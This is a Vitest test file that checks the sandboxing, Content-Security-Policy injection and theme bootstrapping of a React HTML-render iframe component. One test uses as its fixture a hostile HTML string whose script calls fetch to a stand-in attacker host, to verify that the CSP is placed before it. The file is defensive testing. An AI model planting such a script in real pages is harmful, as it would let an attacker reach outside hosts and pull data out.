import * as React from 'react';
import { renderToStaticMarkup } from 'react-dom/server';
import { describe, expect, it } from 'vitest';
import {
  DEFAULT_DARK_HTML_RENDER_THEME,
  DEFAULT_LIGHT_HTML_RENDER_THEME,
  HTML_RENDER_RPC_METHODS,
  injectHtmlRenderBootstrap,
} from '@slopus/happy-wire';
import { HtmlRenderFrame } from './HtmlRenderFrame.web';

describe('HtmlRenderFrame.web sandbox contract', () => {
  it('renders an opaque-origin sandboxed iframe without allow-same-origin and injects CSP + theme', () => {
    const rawHtml = '<!doctype html><html><body><div id="app">Hello</div></body></html>';
    const markup = renderToStaticMarkup(
      React.createElement(HtmlRenderFrame, {
        html: rawHtml,
        title: 'Demo Visual',
        theme: DEFAULT_LIGHT_HTML_RENDER_THEME,
        height: 420,
      }),
    );

    expect(markup).toContain('<iframe');
    expect(markup).toContain('sandbox="allow-scripts allow-forms"');
    expect(markup).not.toContain('allow-same-origin');
    expect(markup).not.toContain('allow-popups');
    expect(markup).not.toContain('allow-downloads');
    expect(markup).not.toContain('allow-top-navigation');
    expect(markup).toContain('referrerPolicy="no-referrer"');
    expect(markup).toContain('background-color:transparent');
    expect(markup).toContain('height:420px');
    expect(markup).toContain('Content-Security-Policy');
    expect(markup).toContain('connect-src &#x27;none&#x27;');
    expect(markup).not.toContain('unsafe-eval');
    expect(markup).not.toContain('https:');
    expect(markup).toContain('paws-theme');
    expect(markup).toContain('paws-html-render-bootstrap');
    expect(markup).toContain(HTML_RENDER_RPC_METHODS.sizeChanged);
  });

  it('places CSP meta before any pre-head script inside srcDoc', () => {
    const hostile =
      '<!doctype html><script>fetch("https://attacker.example")</script><html><head></head><body>Hi</body></html>';
    const markup = renderToStaticMarkup(
      React.createElement(HtmlRenderFrame, {
        html: hostile,
        title: 'Hostile Preamble',
        theme: DEFAULT_LIGHT_HTML_RENDER_THEME,
        height: 300,
      }),
    );
    const cspIdx = markup.indexOf('paws-html-render-csp');
    const scriptIdx = markup.indexOf('fetch(&quot;https://attacker.example&quot;)');
    expect(cspIdx).toBeGreaterThan(-1);
    expect(scriptIdx).toBeGreaterThan(cspIdx);
  });

  it('replaces theme styles idempotently on already-bootstrapped documents', () => {
    const once = injectHtmlRenderBootstrap('<!doctype html><html><body>Hi</body></html>', {
      theme: DEFAULT_LIGHT_HTML_RENDER_THEME,
    });
    const twice = injectHtmlRenderBootstrap(once, {
      theme: DEFAULT_DARK_HTML_RENDER_THEME,
    });
    expect(twice).toContain('color-scheme:dark');
    expect(twice.match(/id="paws-html-render-bootstrap"/g)?.length).toBe(1);
  });
});
